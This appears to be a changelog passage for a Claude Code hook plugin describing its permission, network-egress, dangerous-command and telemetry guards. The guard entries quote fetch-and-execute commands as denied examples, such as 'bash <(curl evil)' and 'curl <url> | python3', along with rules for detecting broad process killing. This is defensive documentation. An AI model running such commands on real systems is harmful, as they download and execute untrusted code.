(count unchanged, 2026-07-27): every ork ASK tier is now skipped under `bypassPermissions`, and the process-termination rule was rewritten around breadth. `--dangerously-skip-permissions` switches off CC's OWN permission engine; it does NOT switch off a PreToolUse hook answering `ask`, which CC honours on top of whatever mode the session is in. So ork re-introduced confirmation prompts for users who had explicitly opted out, in every repo ork is installed in. New `lib/guards.ts:isBypassMode()` (reads `permissionMode === 'bypassPermissions'`, with a snake_case fallback so a key rename cannot silently un-gate it); applied to the ASK tiers of dangerous-command-blocker, network-egress-guard, compound-command-validator, context-file-budget-guard, and task-agent-advisor (which degrades to its old advisory `additionalContext` rather than falling fully silent). DENY tiers are deliberately untouched: catastrophic commands are exactly what an unattended bypass run needs blocking. ONE documented exception: `pretool/task/fable-spend-consent` still asks, because it gates MONEY not permissions, and the flag says nothing about spend (`ORK_FABLE_OK=1` remains the pre-consent path). Same change set: `types.ts` `permissionMode` now mirrors `claude --permission-mode` verbatim (it listed 4 of the 7 values, so `bypassPermissions` was not even expressible). Second half: the process-termination ASK was a bare `\b(kill|pkill|killall)\s+`, the noisiest entry in the tier, firing on every `pkill -f my-test.sh` an agent ran to clean up a process it had started one line earlier. Replaced by `processTerminationAsk()`, which asks on breadth or force (`killall` anything, `-9`/`-KILL`/`-SIGKILL`, `pkill -u`, bare-name `pkill node`, which on a multi-session machine takes out every other session) and allows precision (`pkill -f` at a target carrying a path separator or script extension, `kill <pid>`). A helper, not a regex: the rule is "how many processes can this match", which does not reduce to one readable pattern. New `bypass-mode-ask-gate.test.ts` pins the cross-hook invariant (each ASK site asks in default mode AND falls silent in bypass; DENY survives both) so a future ASK site that forgets the gate shows up as a gap in one list; 22 tests there plus 16 in dangerous-command-blocker.test.ts and 5 in guards.test.ts.

(count unchanged, 2026-07-26): prompt/visual-style-nudge added INSIDE prompt/unified-dispatcher (no hooks.json entry). The visual-style rule works but DECAYS: `.claude/rules/*.md` gets re-surfaced by instructions-loaded/priority-map every time a matching file is touched, but `src/rules/visual-style.md` lives OUTSIDE that dir and is reachable only via a one-line CLAUDE.md pointer, so it loads once at session start and nothing re-fires it. Measured 2026-07-26: 6+ manual "vis in ascii emojies" re-asks in one session. The sub-hook re-anchors the rule on prompts wanting a shaped answer (status/compare/options/explain/show-me, plus explicit viz asks). Deliberately NOT once-per-session like executor-route-nudge — firing once would reproduce the decay it exists to fix — so it is throttled by prompt count (fires on the 1st qualifying prompt, then every 8th). Zero permanent system-prompt cost; per-turn only when fired, inside the dispatcher's 800t cap. 10 tests, both throttle failure modes mutation-checked (once-per-session -> 1 fail, every-turn -> 2 fails).

(count unchanged, 2026-07-26): pretool/write-edit/context-file-budget-guard added inside sync-write-edit-dispatcher (retro-hardening mechanism 6, no new hooks.json entry). MEMORY.md/CLAUDE.md load into every session and their ceilings fail silently (MEMORY.md stops loading past ~24 KB with no error); the only prior control was post-hoc (CI perf test / dream report), which on 2026-07-26 surfaced a structurally-unreachable 17 KB index target only at the END of the rebuild. The guard projects the post-write byte size BEFORE the write lands and ASKs when it crosses budget (MEMORY.md 17 KB, CLAUDE.md 20 KB, override ORK_CONTEXT_FILE_BUDGET_BYTES). ASK not DENY, per the #2947 display-lint lesson. Edit projection reads-and-applies old_string/new_string (a plain size delta is wrong for replace_all/multi-occurrence — test-pinned). Hot-path note: non-guarded files exit on a basename lookup with zero file I/O; the read happens only for the two guarded basenames. 12 tests in context-file-budget-guard.test.ts including multi-byte (bytes-not-chars) and fail-open paths.

(count unchanged, 2026-07-24): spawn-log name-shadowing fixed at the only observable point (M170/#3129). CC's SubagentStart payload puts a named spawn's NAME in agent_type, shadowing the real type — 20.7% of a 30d window was unclassifiable and every catalog metric undercounted. pretool/task/spawn-intent-logger now records the (subagent_type, agent_name) pair from tool_input (and logs the general-purpose default when a named spawn omits the type — previously those spawns were skipped entirely); subagent-start/subagent-validator documents the shadowing at its write site. run-activation-audit.sh joins start rows against the pretool name map and prints how many it resolved. Start rows themselves stay as-is: the real type is structurally absent from that event.

(count unchanged, 2026-07-24): prompt/executor-route-nudge added INSIDE prompt/unified-dispatcher (M170/#3127, no hooks.json entry). Skill telemetry showed think skills at 141 runs/30d vs executor skills at 6, and 43 traced router hand-offs reached ZERO executors — build-shaped goals get worked inline, so the executors' specialist wiring never activates. The sub-hook fires at most once per session: a build/fix-verb goal prompt (>=40 chars, no explicit /ork: invocation) gets a one-line reminder that /ork:implement, /ork:fix-issue, /ork:cover carry the specialist wiring. Self-gated via a session flag file rather than runOnce, because it must watch every prompt until the first build-shaped one. Companion change: ork:auto SKILL.md hand-off section now mandates the Skill-tool invocation in the same turn as the user's nod (a hand-off is an invocation, not a recommendation).

(217 -> 219: M170/#3126 2026-07-24 — new pretool/task/workflow-agenttype-advisor on PreToolUse[Workflow], plus a second dispatch ref on the same new Workflow matcher routing the existing lifecycle/webhook-forwarder (dispatch-count convention: both entries stamp the total). The 2026-07 cross-account audit found workflow-internal spawns are the largest generic bucket (3,559/30d, 49% of all traffic) and structurally invisible to the Task-side advisor (Workflow stages never pass PreToolUse[Task]). The new hook scans an inline `script` for agent() call sites; when NONE set opts.agentType it injects an advisory with the stage-shape -> specialist table from dynamic-workflow-patterns.md. Advisory only: always allow, silent for named/scriptPath runs, silent when >=1 stage is already typed. Same change set types the shipped scripts: audit-full-mapreduce STAGE_AGENT now covers architecture -> ork:system-design-reviewer and dependencies -> ork:security-auditor (mixed "full" stays generic by design), and cover/heal-loop's repair stage runs as ork:test-generator.)

(count unchanged, 2026-07-24): pretool/bash network-egress-guard DENY tier is now QUOTE-AWARE (#3122). It scanned `normalizeSingle(raw)`, which strips quote characters but keeps their CONTENT, so a quoted mention of an RCE pattern (a `grep`/`rg` search string, an `echo`, a commit message) was hard-BLOCKED as if it were an invocation. Hit live while grepping test files. The DENY tier now scans `egressDenyScanView(raw)`: quoted regions are blanked EXCEPT the argument an interpreter executes (`eval "…"`, `bash -c`, `python -c`, node/perl/ruby `-e`, php `-r`), so `bash -c "bash <(curl evil)"` still DENIES while `grep "bash <(curl x)"` ALLOWS. The ASK tier deliberately keeps the raw normalized command (it must still see quoted URLs for the host-allowlist checks). New network-egress-guard.test.ts adds the full allow/deny matrix (18 cases; the guard previously had no behavioral test).

(count unchanged, 2026-07-24): pretool/bash compound-command-validator deny for a process substitution feeding an interpreter (`bash <(curl x)`, `python3 <(curl x)`) now appends the same fetch-to-file REDIRECT as the pipe guard. It is the procsub spelling of `curl | bash`, so the reason must name the allowed shape or the model re-emits it (CC keeps no memory of a denied command). Scoped: the redirect is appended ONLY for `process substitution feeding ...` findings; brace expansion / IFS / nested-substitution findings keep the generic "rewrite plainly" guidance (they have no fetch-to-file analogue). 2 tests added. Parity with the pipe-guard change below.

(count unchanged, 2026-07-24): pretool/bash dangerous-command-blocker pipe-to-interpreter deny now REDIRECTS instead of dead-ending. permissionDecisionReason is fed back to the model on a PreToolUse deny, and CC keeps no memory of a denied command (no dedup, no backoff), so a bare "blocked, dangerous" reason made the model re-emit the same `curl <url> | python3` idiom every turn and every session, hitting the same wall forever. `pipesToShellInterpreter` now returns `'exec' | 'interpreter' | null`; the deny reason names the allowed shape per case (fetch to a file, then read it locally; local data into an interpreter stays allowed per #3096). Message text was unpinned by tests, so 2 redirect assertions were added.

(215 -> 217: #3327 2026-08-09 — registered the last 2 never-listened CC hook events as OBSERVER-ONLY telemetry hooks (never block, never modify): lifecycle/directory-added (DirectoryAdded, CC 2.1.219 — fires on /add-dir or SDK register_repo_root) and notification/message-display-observer (MessageDisplay, CC 2.1.152). Both async t=5, matcher *, logHook size-capped metrics only — no content or path body logged; webhook forwarding deferred, see INTENTIONAL_EXCLUSIONS in webhook-forwarder-coverage.test.ts. **CORRECTS the 2026-07-15 note below**: `claude plugin validate` on CC 2.1.226 ACCEPTS hooks.MessageDisplay and hooks.DirectoryAdded. Re-probed against a copy of the built plugin — the validator still reads hooks/hooks.json and still rejects unknown keys (a fabricated `TotallyBogusEventZZZ` key failed with `hooks.TotallyBogusEventZZZ: Invalid key in record`), so the check is live, not disabled; these two keys are simply in its schema now. #3327 did NOT re-run ork's rules materialization against the added directory as the issue proposed: the payload field carrying the path is unverified against the binary, and materializeAntipatternRules writes byte-identical content to every target, so a second copy costs context tokens rather than correcting anything.)

(216 -> 218: P3-A3 2026-07-15 — registered 2 never-listened CC 2.1.208 events as OBSERVER-ONLY telemetry hooks (never block, never modify): prompt/prompt-expansion-observer (UserPromptExpansion), posttool/tool-batch-observer (PostToolBatch); MessageDisplay observer was reverted same-day — `claude plugin validate` rejected hooks.MessageDisplay as an invalid key in plugin manifests. **STALE as of CC 2.1.226 — see the #3327 entry above.** All async t=5, matcher *, logHook size-capped metrics only — no content logged; webhook forwarding deliberately deferred on these high-frequency events, see INTENTIONAL_EXCLUSIONS in webhook-forwarder-coverage.test.ts)

(215 -> 216: #2475 InstructionsLoaded re-architecture — the real event is SINGLE-FILE {file_path, memory_type, load_reason}; per-file handlers (token-budget, smart-suggestions) stay on InstructionsLoaded with session-state accumulation + systemMessage-only output (output-guard strips additionalContext there); whole-set handlers (priority-map, content-dedup, rule-conflicts, drift-detection, debt-surfacer) moved to the NEW SessionStart instructions-loaded/session-rules-audit (async t=5), which reads CLAUDE.md + .claude/rules/*.md from disk where additionalContext IS honored)

(re-registered subagent-stop/unified-dispatcher, orphaned since v7.30.0/#1206 — agent-usage + subagent-quality analytics writer)

(18 once:true context loaders).

#3023 (2026-07-20, 216 -> 217): lifecycle/analytics-liveness-check (SessionStart, async t=5) peer-compares the independent JSONL writers under ~/.claude/analytics/ (skill-usage, agent-usage, hook-timing) and warns when one is stale >=48h while a sibling wrote within 24h — i.e. the pipeline is provably alive and that writer is provably dead. Motivated by skill-usage.jsonl recording ONE entry between 2026-03-07 and 2026-07-13 while agent-usage logged 245-1132 events/day; nothing warned for four months. Silent by design when the analytics dir is absent, fewer than two watched files exist, or ALL files are stale (an idle machine is not a dead writer). Opt-out ORK_NO_ANALYTICS_LIVENESS_WARN=1; dir override ORK_ANALYTICS_DIR (tests). Shipped alongside SQLite migration 003-routing-edges.sql (user_version 2 -> 3, routing_edge view, 120s-bounded).

#2590 (2026-07-10): lifecycle/telemetry-dark-check (SessionStart, async t=5) warns when $ORCHESTKIT_HOOK_TOKEN is set but $ORCHESTKIT_HOOK_URL is unset AND local .claude/telemetry/*.jsonl is accumulating (>64KiB) — telemetry-sync silently no-ops and rotated files never clear; inverse of #1860; opt-out ORK_NO_TELEMETRY_DARK_WARN=1.

#2376 (2026-07-10): removed orphaned subagent-start/subagent-context-stager (importable via registry but never in hooks.json → never dispatched; lib/spawn-depth.ts resolveAndRecordDepth deleted with it — the unwritten agent-depth.json registry was the issue's one real defect; staging owned by HQ per #897).

#959-regression fix (2026-07-09): PreToolUse Skill matcher block restored — pretool/skill/skill-tracker re-dispatched (async, t=5; dropped by the #959 hooks.json rework), reviving skill-usage.log + sessions.db skill_invocation (M168's only feeder) + skill-channels.jsonl main channel (#2154).

#debt: posttool/write/debt-marker-tracker (PostToolUse Write/Edit, async) captures `// ork-debt: <choice>, upgrade to <path>, when <trigger>` markers; instructions-loaded/debt-surfacer renders them as a session-start ledger — the counterpart to the YAGNI gate (prevent over-engineering) that records deliberate under-engineering.

#2371: pretool/task/spawn-intent-logger (PreToolUse[Task] via sync-task-dispatcher) records subagent_type+description spawn intents (SubagentStart carries neither — live-verified CC 2.1.173); subagent-validator omits spawn_depth without real parent lineage; task-agent-advisor nudges domain-shaped general-purpose tasks toward ork specialists.

#2335: worktree/worktree-provisioner (WorktreeCreate) OWNS provisioning per current CC contract (git worktree add + bare path on stdout; absorbs enter-registrar children-bus/pending-marker post-create and the logger monorepo advisory; sparsePaths honored via sparse-checkout).

M168 Phase 4 (#1914): worktree/exit-finalizer (WorktreeRemove) + pretool/settings-override-resolver (PreToolUse) — Layer 4 worktree advisory `children-bus` + per-session settings overrides backed by SQLite.

M168 Phase 3 (#1913): posttool/chain-staleness-checker (PostToolUse) — Layer 3 events.jsonl event-log at ~/.local/state/orchestkit/events.jsonl with POSIX O_APPEND atomic writes, 10MB rotation to .1, cursor-based reads, and a discriminated-union Event schema (goal_converged|chain_stale|chain_phase_changed|session_end|worktree_done|pr_merged). Rate-limited per-session (5min) chain-staleness checks. (#2217 drift cleanup: stop/goal-convergence-emitter removed — CC owns goal-current.json; stop/goal-tracker already writes goal-history.jsonl.) M168 Phase 2 (#1912): lifecycle/session-registrar (SessionStart) + lifecycle/session-finalizer (SessionEnd) + posttool/heartbeat (PostToolUse) — Layer 1 SQLite session registry at ~/.local/state/orchestkit/sessions.db with WAL pragmas, schema migrations, BEGIN IMMEDIATE retry, and PRAGMA integrity_check auto-quarantine; replaces broken agent-watchdog (#1830) liveness semantics.

#1884: lifecycle/sweep-stale-worktrees — SessionStart async hook removes sibling directories matching `<repo>-*` that are NOT in `git worktree list`, have zero files (find -type f), and are >1h old; closes the trap where aborted Agent(isolation:"worktree") runs leave empty paths that block fresh `git worktree add`. Opt-out via ORK_NO_STALE_SWEEP=1. M141 #1860: lifecycle/hook-token-check — SessionStart async hook scans .claude/settings.local.json (project + ~) for type:http entries that reference $ORCHESTKIT_HOOK_TOKEN; emits a single stderr banner when the env var is unset (defense-in-depth, paired with generate-http-hooks --write refusal). M138 #1826: lifecycle/cleanup-envelope-corruption — SessionStart async hook quarantines historical `{"continue":true,...}`-named entries under ~/.claude/hooks/sessions/ and <projectDir>/.worktrees/ (recurrence of #1250 reached EnterWorktree's name path); idempotent via ~/.claude/.orchestkit-envelope-cleanup-done marker. Paired with safeIdentifier() guard in lib/safe-fs.ts applied at WorktreeCreate.name read + getSessionTempDir(sessionId). M119 #1815: lifecycle/rules-size-check — SessionStart async hook warns when .claude/rules/*.md exceeds 35k chars (12.5% safety margin under CC's 40k auto-load cliff). Operator-facing stderr signal; references CONTRIBUTING-SKILLS.md storage-patterns (#1816). M119 PR-2 (#1794 follow-up): prompt/worktree-advisory-consumer — UserPromptSubmit reads .claude/state/worktree-advisory-*.md written by worktree-lifecycle-logger on monorepo detect, injects sparsePaths nudge as additionalContext (CC doesn't consume it on WorktreeCreate event itself). M119 (#1795) / M104 PR-A: lifecycle/ask-fallback-injector — SessionStart async hook injects text-prompt reminder when ORK_ASK_FALLBACK=text is set; pins to cached prompt prefix (previously UserPromptSubmit, re-injected per turn). Webhook forwarder is standalone async on ALL 27 events (v7.29.0: decoupled from dispatchers — zero inline forwarder calls). M121 #1489: posttool metrics-dispatcher fans out webhook-forwarder+metrics-bridge+context-crossing-warn in-process on the catchall matcher (2 hooks.json entries collapsed into 1). M119 #1476: nudge-outcome-resolver added on SessionStart to close the pre-compact-prompt feedback loop. M126 #1543: posttool/secret-handler scans Read/Bash/Grep/Glob for API keys + private blocks via CC 2.1.121 updatedToolOutput; OFF by default, ORK_SECRET_HOOK=AUDIT|REDACT to enable. M130 #1487: lifecycle/cc-version-check warns when running CC drifts from feature matrix. M140 Bundle B (#1790, #1791): prompt/goal-tracker, stop/goal-tracker and lifecycle/goal-budget-guard keep /goal run history in .claude/state/goal-history.jsonl; the run budget and its brake are described in the 2026-11-26 #4684 entry above. All timeouts in SECONDS per CC spec.
